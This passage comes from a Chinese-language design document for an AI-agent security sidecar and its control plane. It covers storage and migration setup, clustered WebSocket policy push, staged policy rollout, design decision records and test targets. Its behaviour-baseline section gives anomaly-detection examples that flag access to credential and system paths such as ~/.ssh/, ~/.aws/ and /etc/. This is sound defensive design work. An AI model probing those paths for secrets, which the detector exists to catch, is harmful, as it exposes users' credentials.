| SidecarStore | SQLite | PostgreSQL + Redis（缓存） |
| AuditStore | SQLite | PostgreSQL（热数据）+ S3（冷数据归档） |

### 5.3 配置

```yaml
storage:
  policy:
    driver: sqlite             # sqlite | postgres
    sqlite_path: ./cp.db
    postgres_dsn: ""           # postgres://user:pass@host:5432/indie

  sidecar:
    driver: sqlite
    sqlite_path: ./cp.db
    postgres_dsn: ""
    redis_url: ""              # 可选，用于缓存在线状态

  audit:
    driver: sqlite
    sqlite_path: ./cp_audit.db
    postgres_dsn: ""
    s3_bucket: ""              # 可选，原始日志归档
    s3_prefix: "audit-raw/"
    hot_retention_days: 30     # PostgreSQL 保留 30 天热数据
```

### 5.4 数据库迁移

使用简单的 SQL 迁移文件管理：
```
internal/cp/store/migrations/
    001_create_policies.sql
    002_create_sidecars.sql
    003_create_audit_events.sql
    004_create_policy_rollouts.sql
    005_create_sidecar_labels.sql
```

启动时按版本号顺序执行未执行的迁移。

---

## 六、阶段五：集群化 + 高级能力（16 周+）

### 6.1 控制面集群架构

```
                    ┌─────────────┐
                    │   Nginx/LB  │
                    └──────┬──────┘
                           │
              ┌────────────┼────────────┐
              │            │            │
        ┌─────┴───┐  ┌────┴────┐  ┌───┴─────┐
        │ CP-Node1│  │ CP-Node2│  │ CP-Node3│
        └────┬────┘  └────┬────┘  └────┬────┘
             │            │            │
        ┌────┴────────────┴────────────┴────┐
        │          共享存储层                 │
        │  ┌──────────┐  ┌────────────────┐  │
        │  │PostgreSQL│  │    Redis       │  │
        │  │(元数据)   │  │  (会话/缓存)    │  │
        │  └──────────┘  └────────────────┘  │
        └─────────────────────────────────────┘
```

### 6.2 集群关键设计

#### 6.2.1 API 无状态化

所有 API handler 不持有任何本地状态，状态全部通过存储层获取。

#### 6.2.2 WebSocket 会话粘滞

问题：Sidecar 的 WS 长连接固定在某个 CP 节点，策略推送需要路由到正确的节点。

方案：
1. Sidecar WS 连接信息存入 Redis：`sidecar:ws:{id} → cp_node_id`
2. 策略更新发布到 Redis Pub/Sub：`policy:updated → version`
3. 各 CP 节点订阅该频道，收到后查找该 sidecar 的 WS 连接在哪个节点
4. 如果在本节点，直接推送；如果不在，通过 Redis 通知目标节点

#### 6.2.3 审计接收去重

Sidecar 的 outbox 是 at-least-once 语义，可能重复上报。

解决：`event_hash` 唯一索引，PostgreSQL 用 `INSERT ... ON CONFLICT DO NOTHING`。

### 6.3 策略灰度发布

#### 6.3.1 Sidecar 标签系统

```yaml
# Sidecar 启动时上报 labels
enterprise:
    identity:
        labels:
            team: backend
            env: production
            region: us-east-1
```

#### 6.3.2 灰度流程

```
1. 创建新版本策略 v7
2. 创建灰度规则：target_label="team:backend", percentage=10
3. 控制面只向匹配标签且命中灰度比例的 sidecar 推送 v7
4. 观察审计数据，确认无误报
5. 调整 percentage 到 50 → 100
6. 灰度完成，v7 变为正式版本
7. 如果发现问题，一键回滚到 v6
```

### 6.4 行为基线（AI 安全智能体）

#### 6.4.1 数据采集

从审计事件中提取行为特征：
- 每个 Subject（User+Device）的常用工具列表
- 常用文件路径模式
- 常用域名/端点
- 操作时间模式

#### 6.4.2 基线学习

```
用户 A（前端开发）：
  常用工具: read_file, write_file, grep, npm, git
  常用路径: /src/, /components/, /package.json
  不常用: /etc/, ~/.ssh/, 数据库操作
  
基线: 当用户 A 访问 /etc/ 或执行数据库操作时 → 异常
```

#### 6.4.3 异常检测 API

```
POST /api/v1/baseline/check
  Body: {
    "sidecar_id": "...",
    "tool_call": { ... }
  }
  Response: {
    "is_anomaly": true,
    "reason": "user rarely accesses ~/.aws/ directory",
    "confidence": 0.85
  }
```

---

## 七、版本路线图

| 版本 | 时间 | 核心能力 |
|------|------|---------|
| v0.4.0 | 当前 | Sidecar 基础功能（策略拦截、审计、成本、Dashboard） |
| v0.4.1 | +2 周 | 策略规则扩充 + 规则验证工具 + 配置 DB 化 + 性能基线 |
| v0.5.0 | +6 周 | 控制面单机版（API + WS + 策略下发 + 审计接收） |
| v0.6.0 | +10 周 | 控制面 Dashboard + 策略模板 |
| v0.7.0 | +14 周 | 存储抽象 + PostgreSQL 支持 |
| v0.8.0 | +16 周 | 策略灰度发布 + Sidecar 标签 |
| v1.0.0 | +20 周 | 控制面集群 + 行为基线 + 合规报表 |

---

## 八、关键设计决策记录

### ADR-001：Sidecar 存储使用 SQLite

**决策**：Sidecar 本地存储使用 SQLite（WAL 模式）
**理由**：
- Sidecar 是单节点单进程，不需要多写
- SQLite 零依赖，用户无需额外安装数据库
- WAL 模式读写性能足够（审计写入 < 2ms）
- 14 天热数据 + 5GB 限制，SQLite 完全胜任
**备选**：BadgerDB、BoltDB
**推翻条件**：单机审计日志超过 5GB 时需要换嵌入式 KV 存储

### ADR-002：控制面 MVP 存储使用 SQLite

**决策**：控制面 MVP 阶段使用 SQLite，阶段四再抽象接口支持 PostgreSQL
**理由**：
- MVP 阶段不需要高并发写入
- 100 个 sidecar 以内，SQLite 完全够用
- 减少 MVP 部署依赖（不需要额外跑一个 PostgreSQL）
- 后期通过接口抽象，替换存储实现不需要改业务代码
**推翻条件**：sidecar 数量超过 500 或审计写入 QPS 超过 1000 时需要上 PostgreSQL

### ADR-003：WebSocket 自实现，不使用第三方库

**决策**：WebSocket 客户端/服务端全部自实现
**理由**：
- 已有 sidecar 的 wsclient 纯 Go 实现（零依赖）
- 服务端实现逻辑类似，复用帧解析代码
- 减少外部依赖，提高可控性
**风险**：需要自己处理帧分片、心跳、异常关闭等边界情况
**缓解**：已有 sidecar 客户端代码作为参考，且有完整测试

### ADR-004：策略签名使用 Ed25519/RS256（非对称密钥）

**决策**：策略签名使用 Ed25519（首选）或 RS256，不用 HS256
**理由**：
- 代码实现（`internal/enterprise/policy_verifier.go`）已支持 Ed25519 和 RS256
- 非对称签名更适合企业场景（控制面持有私钥，sidecar 只验证公钥）
- Ed25519 签名短、验证快、安全性高于 HS256
**推翻条件**：无

### ADR-005：Dashboard 前端代码提取并复用

**决策**：将 Sidecar Dashboard 的前端代码（`index_html.go`）提取为独立静态文件，控制面复用
**理由**：
- Sidecar Dashboard 已有完整的 8 个面板、20+ API、UI Schema 驱动架构
- 控制面只需新增 Sidecar 管理、策略管理等专属面板
- 前端逻辑大部分可复用（表格渲染、筛选、分页、审批操作）
- 减少重复开发，保持 UI 一致性
**实施方式**：
- 使用 `//go:embed` 嵌入 `web/dashboard/` 静态文件
- Sidecar 和控制面共用同一套前端
- 通过 UI Schema 区分数据来源（sidecar 本地 API vs control-plane API）
**推翻条件**：如果前端交互复杂度大幅提升（如拖拽、实时协作编辑），考虑改用现代前端框架

### ADR-006：Dashboard 使用内嵌 HTML/JS，不分离前后端

**决策**：控制面 Dashboard 使用 Go template 渲染 HTML，内嵌 JS
**理由**：
- 减少构建复杂度（不需要 Node.js 构建流程）
- 部署简单（一个二进制 + 静态文件）
- MVP 阶段不需要复杂的前端交互
**推翻条件**：Dashboard 交互复杂度超过阈值（如拖拽、实时协作编辑）时考虑分离

### ADR-007：配置管理从 YAML 文件迁移到 SQLite

**决策**：Sidecar 和控制面的配置存储在 SQLite `configurations` 表中，YAML 文件仅作为首次启动的种子
**理由**：
- 配置变更有完整历史记录，支持回滚和审计
- Dashboard 修改配置不需要文件写入，减少竞态风险
- 控制面场景下，配置同步逻辑与本地存储一致（都写 DB）
- 配置文件损坏不影响配置恢复（DB 有 WAL 保护）
**迁移方案**：首次启动时将 `indie.yaml` 导入 `configurations` 表，后续以 DB 为准
**推翻条件**：如果配置量增长到需要分布式配置中心（如 etcd），需要重新评估

---

## 九、测试策略

### 9.1 Sidecar 测试

| 类型 | 位置 | 覆盖内容 |
|------|------|---------|
| 单元测试 | `internal/*/` | 各模块独立逻辑 |
| 集成测试 | `internal/integration/` | 端到端拦截链路 |
| 策略测试 | `internal/policy/engine_test.go` | 规则匹配、绕过防护 |
| 性能测试 | `make perf-baseline` | Benchmark 拦截延迟 |
| 故障注入 | `scripts/fault_*.sh` | 策略文件缺失/损坏 |

### 9.2 控制面测试

| 类型 | 位置 | 覆盖内容 |
|------|------|---------|
| 单元测试 | `internal/cp/*/` | 各模块独立逻辑 |
| API 测试 | `internal/cp/api/*_test.go` | HTTP API 正确性 |
| WS 测试 | `internal/cp/wsgw/*_test.go` | 连接管理、心跳、推送 |
| 集成测试 | 新增 `internal/cp/integration/` | sidecar ↔ control-plane 联调 |
| 压力测试 | 新增 `scripts/load_cp.sh` | 多 sidecar 并发连接 |

### 9.3 验收标准

| 指标 | 目标 | 验证方式 |
|------|------|---------|
| Sidecar 误报率 | < 5% | `make check-full` |
| P0 拦截延迟 | < 10ms | Benchmark |
| Sidecar 故障率 | < 0.01% | 集成测试 |
| 控制面策略生效延迟 | < 5s | 集成测试（下发到生效） |
| 审计补传成功率 | > 99.9% | 断连重连测试 |
| 控制面支持 sidecar 数量 | > 500（单机） | 压力测试 |
